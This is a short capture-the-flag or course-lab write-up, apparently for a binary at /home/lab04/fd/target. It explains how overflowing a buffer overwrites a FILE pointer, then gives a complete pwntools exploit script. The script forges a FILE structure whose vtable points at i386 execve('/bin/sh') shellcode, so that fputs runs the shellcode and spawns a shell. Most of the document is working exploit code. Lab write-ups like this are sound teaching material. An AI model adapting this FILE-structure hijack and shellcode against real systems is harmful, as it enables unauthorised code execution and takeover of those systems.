## Description
After writing the first 256 bytes into the `st.buf`, we can overwrite the `FILE* fp` in `st.fp`. We can have it point to our buffer, and use pwntools `FileStructure` to craft a file object. So when fputs is executed, it will attempt to write to our file. There are a couple checks it does before reaching `_IO_vtable_check`. If the check passes, it will call a function in the vtable of the file with an offset to the function it is trying to call. I couldn't find much good info on where exactly the offsets are located, so I just debugged and adjusted payload values until the exploit would reach the call instruction. Then, I just needed to put the right address for vtable so our shellcode gets called.    
## Exploit

```
#!/usr/bin/env python3
from pwn import *
import sys

# Configuration
context.update(arch='i386', os='linux')


shellcode = asm('''
        /* execve(path='/bin///sh', argv=['sh'], envp=0) */
        /* push '/bin///sh\x00' */
        push 0x68
        push 0x732f2f2f
        push 0x6e69622f
        mov ebx, esp
        /* push argument array ['sh\x00'] */
        /* push 'sh\x00\x00' */
        push 0x1010101
        xor dword ptr [esp], 0x1016972
        xor ecx, ecx
        push ecx /* null terminate */
        push 4
        pop ecx
        add ecx, esp
        push ecx /* 'sh\x00' */
        mov ecx, esp
        xor edx, edx
        /* call execve() */
        push 0x4b /* 0xb */
        pop eax
        xor eax, 0x40
        int 0x80
    ''')


argv1_addr = 0xffffdfb2
bufstart = 0xffffdc68
fileStr = FileStructure(null=0xffffdd14)
fileStr.flags = 0xfbad1807 # or use flags by name:
fileStr._IO_buf_base = 0xcafebabe
fileStr._IO_buf_end = 0xfacef00d

# this will be set into ebx before executing 'call [ebx+0x1c]'. configured so it will point to the argv
fileStr.vtable = bufstart+224-0x1c 
payload = b''
payload += bytes(fileStr)
payload += p32(argv1_addr)
payload += cyclic(16, alphabet=string.ascii_uppercase).encode('utf-8')
payload += p32(0x1) # compared for mutex lock
payload += b'AAAA'
payload += p32(0x80e9380) # comparison value such that we reach vtable check1
payload += cyclic(40, alphabet=string.digits).encode('utf-8')
payload += p32(argv1_addr) # go to our shellcode 
payload += cyclic(28)
payload += p32(bufstart) #overwrite FILE* with our fake file structure in the buffer
gs = '''
init-pwndbg
b main
c
b *0x804cd3c
b *0x804cdb9
c
'''
TARGET = '/home/lab04/fd/target'
args = [TARGET, shellcode]

if '-d' in sys.argv: 
    p = gdb.debug(args, env={}, gdbscript=gs)
else: 
    p = process(args, env={})

print(f"[*] Sending {len(payload)} bytes")
p.sendline(payload)
p.interactive()

```
